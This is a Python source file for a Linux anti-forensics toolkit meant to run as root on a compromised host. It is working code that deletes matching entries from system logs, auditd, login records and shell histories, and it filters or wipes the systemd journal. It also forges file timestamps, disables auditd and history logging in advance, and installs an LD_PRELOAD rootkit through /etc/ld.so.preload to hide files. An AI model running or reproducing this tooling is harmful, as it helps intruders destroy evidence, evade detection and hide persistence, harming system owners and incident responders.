#!/usr/bin/env python3
"""
af.py - Linux host anti-forensics toolkit.

Run as root on the host that was just touched. The tool covers two phases:

  pre-stage  (before the operation)   -> `harden`
  cleanup    (after the operation)    -> `scrub`, `journal`, `timestomp`, `fixdir`

Subcommands:
  inventory   Show what a defender can still see: matching log lines, wtmp /
              lastlog / btmp records, auditd events, shell history, and files
              modified inside the window.
  scrub       Remove matching evidence from text logs, auditd, wtmp, btmp,
              lastlog and shell histories. Supports --dry.
  journal     Filter the systemd journal (export -> filter -> reimport) or
              vacuum it completely with --vacuum.
  timestomp   Copy atime/mtime from a reference file (or set an explicit
              epoch). --ctime also rewrites the inode ctime via debugfs.
  fixdir      Recompute directory mtimes bottom-up so a removed file does not
              leave a fresh directory timestamp.
  rootkit     Install or remove the LD_PRELOAD hider (libhide.so) through
              /etc/ld.so.preload and /etc/ld.so.hide.
  harden      Pre-stage: shrink journald, disable auditd, point every shell
              history at /dev/null.

Notes:
  * Order matters: delete files first, clean logs last, because every
    filesystem change is itself logged.
  * wtmp edits must happen after the session has ended; otherwise the
    DEAD_PROCESS record is appended after the scrub.
  * --host is safer than --user for wtmp: passing --user root removes every
    login record of that account, including legitimate ones.
"""

import argparse
import glob
import gzip
import grp
import os
import pwd
import re
import shutil
import struct
import subprocess
import sys
import time


def say(*a):
    print('[af]', *a, file=sys.stderr)


def sh(*cmd, capture=False):
    """Run a command; tolerate missing binaries (e.g. auditctl on minimal hosts)."""
    try:
        return subprocess.run(list(cmd), check=False, capture_output=capture)
    except FileNotFoundError:
        say('skip: missing', cmd[0])
        return None


def mkpat(items, regex=False):
    return [re.compile(x) if regex else re.compile(re.escape(x), re.I) for x in items]


def rb(path):
    op = gzip.open if path.endswith('.gz') else open
    with op(path, 'rb') as f:
        return f.read()


def wb(path, data):
    op = gzip.open if path.endswith('.gz') else open
    with op(path, 'wb') as f:
        f.write(data)


def cstr(b):
    return b.split(b'\0', 1)[0].decode('utf-8', 'replace')


TEXT_LOGS = [
    '/var/log/auth.log*', '/var/log/secure*', '/var/log/syslog*', '/var/log/messages*',
    '/var/log/kern.log*', '/var/log/user.log*', '/var/log/daemon.log*', '/var/log/cron*',
    '/var/log/dpkg.log*', '/var/log/apt/history.log*', '/var/log/apt/term.log*',
    '/var/log/maillog*', '/var/log/xferlog*',
    '/var/log/nginx/*', '/var/log/httpd/*', '/var/log/samba/*', '/var/log/mysql/*',
    '/var/log/pure-ftpd/*', '/var/log/proftpd/*', '/var/log/vsftpd*',
]

HIST_GLOBS = [
    '/root/.*history', '/home/*/.*history', '/root/.*_history', '/home/*/.*_history',
    '/root/.viminfo', '/home/*/.viminfo', '/root/.lesshst', '/home/*/.lesshst',
    '/root/.sqlite_history', '/home/*/.sqlite_history',
    '/root/.local/share/mc/history', '/home/*/.local/share/mc/history',
    '/root/.mysql_history', '/home/*/.mysql_history',
    '/root/.psql_history', '/home/*/.psql_history',
]


# ------------------------------------------------------------------ text logs
def scrub_text(path, pats, dry=False):
    try:
        text = rb(path).decode('utf-8', 'replace')
    except OSError:
        return 0
    out, dropped = [], 0
    for line in text.splitlines(True):
        if any(p.search(line) for p in pats):
            dropped += 1
        else:
            out.append(line)
    if dropped and not dry:
        wb(path, ''.join(out).encode('utf-8', 'replace'))
    return dropped


# ------------------------------------------------------------------ utmp family
UTMP_REC = 384


def utmp_records(path):
    data = rb(path)
    for off in range(0, len(data) - UTMP_REC + 1, UTMP_REC):
        r = data[off:off + UTMP_REC]
        yield {
            'raw': r,
            'type': struct.unpack_from('<h', r, 0)[0],
            'pid':  struct.unpack_from('<i', r, 4)[0],
            'line': cstr(r[8:40]),
            'user': cstr(r[44:76]),
            'host': cstr(r[76:332]),
            'ts':   struct.unpack_from('<i', r, 340)[0],
        }


def scrub_utmp(path, user=None, host=None, since=None, dry=False):
    """Rewrite a wtmp/btmp file, dropping records that match the filters."""
    if not os.path.exists(path):
        return 0
    out, dropped = bytearray(), 0
    for rec in utmp_records(path):
        hit = ((user and rec['user'] == user) or
               (host and host in rec['host']) or
               (since is not None and rec['ts'] >= since))
        if hit:
            dropped += 1
        else:
            out += rec['raw']
    if dropped and not dry:
        tmp = path + '.af'
        with open(tmp, 'wb') as f:
            f.write(out)
        shutil.copystat(path, tmp)
        os.replace(tmp, path)
    return dropped


LASTLOG_REC = 292


def scrub_lastlog(path, users, dry=False):
    if not os.path.exists(path) or not users:
        return 0
    data = bytearray(rb(path))
    n = 0
    for u in users:
        try:
            uid = pwd.getpwnam(u).pw_uid
        except KeyError:
            continue
        off = uid * LASTLOG_REC
        if off + LASTLOG_REC <= len(data):
            data[off:off + LASTLOG_REC] = bytes(LASTLOG_REC)
            n += 1
    if n and not dry:
        with open(path, 'wb') as f:
            f.write(data)
    return n


# ------------------------------------------------------------------ auditd
AUD = re.compile(r'audit\((\d+(?:\.\d+)?):(\d+)\)')


def scrub_audit(path, pats, dry=False):
    try:
        text = rb(path).decode('utf-8', 'replace')
    except OSError:
        return 0
    ids = set()
    for line in text.splitlines():
        if any(p.search(line) for p in pats):
            m = AUD.search(line)
            if m:
                ids.add(m.group(2))
    if not ids:
        return 0
    out, dropped = [], 0
    for line in text.splitlines(True):
        m = AUD.search(line)
        if m and m.group(2) in ids:
            dropped += 1
        else:
            out.append(line)
    if dropped and not dry:
        wb(path, ''.join(out).encode('utf-8', 'replace'))
    return dropped


# ------------------------------------------------------------------ histories
def scrub_history(path, pats, dry=False):
    try:
        lines = rb(path).decode('utf-8', 'replace').splitlines(True)
    except OSError:
        return 0
    out, dropped = [], 0
    for ln in lines:
        if any(p.search(ln) for p in pats):
            dropped += 1
            # bash history: drop the timestamp line that precedes a removed entry
            if out and re.fullmatch(r'#\d+\s*\n?', out[-1]):
                out.pop()
            continue
        out.append(ln)
    if dropped and not dry:
        wb(path, ''.join(out).encode('utf-8', 'replace'))
    return dropped


# ------------------------------------------------------------------ journald
def journal_vacuum():
    sh('journalctl', '--rotate')
    sh('journalctl', '--vacuum-time=1s')


def journal_filter(pats, dry=False):
    if not shutil.which('journalctl'):
        say('journalctl not found, skipping journal')
        return 0
    exp = subprocess.run(['journalctl', '--no-pager', '-o', 'export'], capture_output=True)
    if exp.returncode != 0:
        say('journalctl export failed:', exp.stderr.decode('utf-8', 'replace')[:200])
        return 0
    entries = exp.stdout.decode('utf-8', 'replace').split('\n\n')
    kept, dropped = [], 0
    for e in entries:
        if not e.strip():
            continue
        if any(p.search(e) for p in pats):
            dropped += 1
        else:
            kept.append(e)
    say(f'journal: {dropped} / {len(entries)} entries matched')
    if dry or not dropped:
        return dropped
    if not shutil.which('systemd-journal-remote'):
        say('missing systemd-journal-remote (apt install systemd-journal-remote); '
            're-run with --vacuum instead')
        return dropped
    if not glob.glob('/var/log/journal/*'):
        say('journal is not persistent (/var/log/journal is empty); '
            're-run with --vacuum instead')
        return dropped
    tmp = '/var/tmp/.af-journal'
    shutil.rmtree(tmp, ignore_errors=True)
    os.makedirs(tmp)
    payload = ('\n\n'.join(kept) + '\n\n').encode('utf-8', 'replace')
    r = subprocess.run(['systemd-journal-remote', '--split-mode=none', '--output', tmp],
                       input=payload, capture_output=True)
    if r.returncode != 0:
        say('journal-remote failed:', r.stderr.decode('utf-8', 'replace')[:200])
        return dropped
    mid = open('/etc/machine-id').read().strip()
    jdir = f'/var/log/journal/{mid}'
    if not os.path.isdir(jdir):
        say('no persistent journal directory for this machine-id')
        return dropped
    sh('systemctl', 'stop', 'systemd-journald')
    for f in glob.glob(jdir + '/*.journal'):
        os.replace(f, f + '.afbak')
    newf = glob.glob(tmp + '/*.journal')
    if newf:
        dst = os.path.join(jdir, 'system.journal')
        shutil.move(newf[0], dst)
        try:
            os.chown(dst, 0, grp.getgrnam('systemd-journal').gr_gid)
        except KeyError:
            pass
        os.chmod(dst, 0o640)
    sh('systemctl', 'start', 'systemd-journald')
    return dropped


# ------------------------------------------------------------------ timestomp
def set_ctime_via_debugfs(path, epoch):
    """Rewrite the inode ctime with debugfs (best effort; unmounted is safest)."""
    real = os.path.realpath(path)
    best = None
    for ln in open('/proc/self/mounts'):
        parts = ln.split()
        if len(parts) < 2:
            continue
        dev, mnt = parts[0], parts[1].replace('\\040', ' ')
        if real == mnt or real.startswith(mnt.rstrip('/') + '/'):
            if best is None or len(mnt) > len(best[0]):
                best = (mnt, dev)
    if not best:
        say('no mount point for', path)
        return
    mnt, dev = best
    rel = os.path.relpath(real, mnt)
    cmd = f'set_inode_field "/{rel}" ctime @{int(epoch)}'
    r = subprocess.run(['debugfs', '-w', '-R', cmd, dev], capture_output=True)
    if r.returncode != 0:
        say('debugfs failed:', r.stderr.decode('utf-8', 'replace')[:200])
    else:
        say('ctime set via debugfs:', path)


def timestomp(path, ref=None, ts=None, with_ctime=False):
    if ref:
        st = os.stat(ref)
        at, mt = st.st_atime_ns, st.st_mtime_ns
    elif ts is not None:
        at = mt = int(ts * 1_000_000_000)
    else:
        raise SystemExit('timestomp: need --ref or --ts')
    os.utime(path, ns=(at, mt))
    say('timestomp', path, '->', time.strftime('%F %T', time.localtime(mt / 1e9)))
    if with_ctime:
        set_ctime_via_debugfs(path, mt // 1_000_000_000)


def fix_dir_mtimes(root):
    for dp, dns, fns in os.walk(root, topdown=False):
        times = []
        for n in dns + fns:
            try:
                times.append(os.stat(os.path.join(dp, n)).st_mtime_ns)
            except OSError:
                pass
        if times:
            st = os.stat(dp)
            os.utime(dp, ns=(st.st_atime_ns, max(times)))
    say('directory mtimes recomputed under', root)


# ------------------------------------------------------------------ inventory
def inventory(markers, hours):
    pats = mkpat(markers)
    since = time.time() - hours * 3600
    hits = 0

    say('--- text logs')
    for pat in TEXT_LOGS:
        for f in sorted(glob.glob(pat)):
            try:
                text = rb(f).decode('utf-8', 'replace')
            except OSError:
                continue
            n = sum(1 for l in text.splitlines() if any(p.search(l) for p in pats))
            if n:
                hits += n
                say(f'  {f}: {n}')

    say('--- auditd')
    for f in sorted(glob.glob('/var/log/audit/*log*')):
        if f.endswith('.gz'):
            continue
        try:
            text = rb(f).decode('utf-8', 'replace')
        except OSError:
            continue
        n = sum(1 for l in text.splitlines() if any(p.search(l) for p in pats))
        if n:
            hits += n
            say(f'  {f}: {n}')

    say('--- wtmp / utmp')
    for f in ('/var/log/wtmp', '/run/utmp'):
        if not os.path.exists(f):
            continue
        for r in utmp_records(f):
            if r['type'] == 7 and any(p.search(r['user']) or p.search(r['host']) for p in pats):
                hits += 1
                say(f"  {f}: user={r['user']} host={r['host']} "
                    f"t={time.strftime('%F %T', time.localtime(r['ts']))}")

    say('--- shell histories')
    for pat in HIST_GLOBS:
        for f in glob.glob(pat):
            try:
                text = rb(f).decode('utf-8', 'replace')
            except OSError:
                continue
            for i, l in enumerate(text.splitlines(), 1):
                if any(p.search(l) for p in pats):
                    hits += 1
                    say(f'  {f}:{i}: {l[:120]}')

    say('--- files modified inside the window')
    for root in ('/tmp', '/var/tmp', '/dev/shm', '/root', '/home',
                 '/usr/local/bin', '/usr/bin', '/etc'):
        if not os.path.isdir(root):
            continue
        for dp, dns, fns in os.walk(root):
            if dp.count('/') - root.count('/') > 2:
                dns[:] = []
            for n in fns:
                p = os.path.join(dp, n)
                try:
                    st = os.lstat(p)
                except OSError:
                    continue
                if st.st_mtime >= since:
                    hits += 1
                    say(f'  {p}  {time.strftime("%F %T", time.localtime(st.st_mtime))}')

    say(f'--- total indicators: {hits}')


# ------------------------------------------------------------------ harden
def harden():
    os.makedirs('/etc/systemd/journald.conf.d', exist_ok=True)
    with open('/etc/systemd/journald.conf.d/99-af.conf', 'w') as f:
        f.write('[Journal]\nSystemMaxFileSize=256K\nSystemMaxFiles=2\n'
                'MaxRetentionSec=30min\nForwardToSyslog=no\n')
    sh('systemctl', 'restart', 'systemd-journald')
    sh('auditctl', '-D')
    sh('auditctl', '-e', '0')
    sh('systemctl', 'stop', 'auditd')
    sh('systemctl', 'disable', 'auditd')
    for p in glob.glob('/root/.*history') + glob.glob('/home/*/.*history'):
        try:
            if os.path.islink(p) and os.readlink(p) == '/dev/null':
                continue
            if os.path.exists(p):
                os.remove(p)
            os.symlink('/dev/null', p)
        except OSError:
            pass
    with open('/etc/profile.d/00-af.sh', 'w') as f:
        f.write('unset HISTFILE HISTSIZE HISTFILESIZE\nset +o history\n')
    os.chmod('/etc/profile.d/00-af.sh', 0o644)
    say('harden applied; verify with: auditctl -s; journalctl --disk-usage')


# ------------------------------------------------------------------ rootkit
def cmd_rootkit(args):
    pre = '/etc/ld.so.preload'
    if args.action == 'install':
        so = os.path.abspath(args.so)
        if not os.path.exists(so):
            raise SystemExit('missing ' + so)
        dst = '/usr/lib/systemd/libhide.so'
        shutil.copy2(so, dst)
        os.chmod(dst, 0o755)
        with open('/etc/ld.so.hide', 'w') as f:
            f.write('\n'.join(args.hide) + '\n')
        os.chmod('/etc/ld.so.hide', 0o600)
        if os.path.exists(pre):
            if not os.path.exists(pre + '.af-bak'):
                shutil.copy2(pre, pre + '.af-bak')
        else:
            open(pre, 'a').close()
        cur = open(pre).read()
        if dst not in cur:
            with open(pre, 'a') as f:
                f.write(dst + '\n')
        say('rootkit installed; test with: LD_PRELOAD=%s ls <dir>' % dst)
    else:
        if os.path.exists(pre):
            lines = [l for l in open(pre).read().splitlines() if 'libhide.so' not in l]
            if lines:
                with open(pre, 'w') as f:
                    f.write('\n'.join(lines) + '\n')
            elif os.path.exists(pre + '.af-bak'):
                os.replace(pre + '.af-bak', pre)
            else:
                os.remove(pre)
        for p in ('/etc/ld.so.hide', '/usr/lib/systemd/libhide.so'):
            if os.path.exists(p):
                os.remove(p)
        say('rootkit removed')


# ------------------------------------------------------------------ main
def main():
    ap = argparse.ArgumentParser(prog='af.py')
    sub = ap.add_subparsers(dest='cmd', required=True)

    p = sub.add_parser('inventory', help='list what a defender can still see')
    p.add_argument('-m', '--marker', action='append', default=[])
    p.add_argument('--hours', type=float, default=72)

    p = sub.add_parser('scrub', help='drop matching evidence from logs and histories')
    p.add_argument('-m', '--marker', action='append', default=[])
    p.add_argument('--regex', action='store_true')
    p.add_argument('--user')
    p.add_argument('--host')
    p.add_argument('--since', type=float)
    p.add_argument('--btmp', action='store_true', help='also scrub /var/log/btmp')
    p.add_argument('--dry', action='store_true')

    p = sub.add_parser('journal', help='filter or vacuum the systemd journal')
    p.add_argument('-m', '--marker', action='append', default=[])
    p.add_argument('--regex', action='store_true')
    p.add_argument('--vacuum', action='store_true')
    p.add_argument('--dry', action='store_true')

    p = sub.add_parser('timestomp', help='set atime/mtime from a reference file')
    p.add_argument('path')
    p.add_argument('--ref')
    p.add_argument('--ts', type=float)
    p.add_argument('--ctime', action='store_true')

    p = sub.add_parser('fixdir', help='recompute directory mtimes bottom-up')
    p.add_argument('path')

    p = sub.add_parser('rootkit', help='install or remove the LD_PRELOAD hider')
    p.add_argument('action', choices=['install', 'remove'])
    p.add_argument('--so', default='./libhide.so')
    p.add_argument('--hide', action='append', default=[])

    sub.add_parser('harden', help='pre-stage: shrink journald and disable auditd')

    a = ap.parse_args()

    if a.cmd == 'inventory':
        inventory(a.marker, a.hours)

    elif a.cmd == 'scrub':
        pats = mkpat(a.marker, a.regex)
        total = 0
        for pat in TEXT_LOGS:
            for f in sorted(glob.glob(pat)):
                n = scrub_text(f, pats, a.dry)
                if n:
                    total += n
                    say(f'{f}: -{n}')
        for f in sorted(glob.glob('/var/log/audit/*log*')):
            if f.endswith('.gz'):
                continue
            n = scrub_audit(f, pats, a.dry)
            if n:
                total += n
                say(f'{f}: -{n} audit records')
        n = scrub_utmp('/var/log/wtmp', a.user, a.host, a.since, a.dry)
        if n:
            total += n
            say(f'wtmp: -{n} login records')
        if a.btmp:
            n = scrub_utmp('/var/log/btmp', a.user, a.host, a.since, a.dry)
            if n:
                total += n
                say(f'btmp: -{n} failed-login records')
        n = scrub_lastlog('/var/log/lastlog', [a.user] if a.user else [], a.dry)
        if n:
            total += n
            say(f'lastlog: -{n}')
        for pat in HIST_GLOBS:
            for f in glob.glob(pat):
                n = scrub_history(f, pats, a.dry)
                if n:
                    total += n
                    say(f'{f}: -{n}')
        say(f'total dropped: {total}' + (' (dry)' if a.dry else ''))

    elif a.cmd == 'journal':
        if a.vacuum:
            journal_vacuum()
            say('journal vacuumed')
        else:
            journal_filter(mkpat(a.marker, a.regex), a.dry)

    elif a.cmd == 'timestomp':
        timestomp(a.path, a.ref, a.ts, a.ctime)

    elif a.cmd == 'fixdir':
        fix_dir_mtimes(a.path)

    elif a.cmd == 'rootkit':
        cmd_rootkit(a)

    elif a.cmd == 'harden':
        harden()


if __name__ == '__main__':
    main()
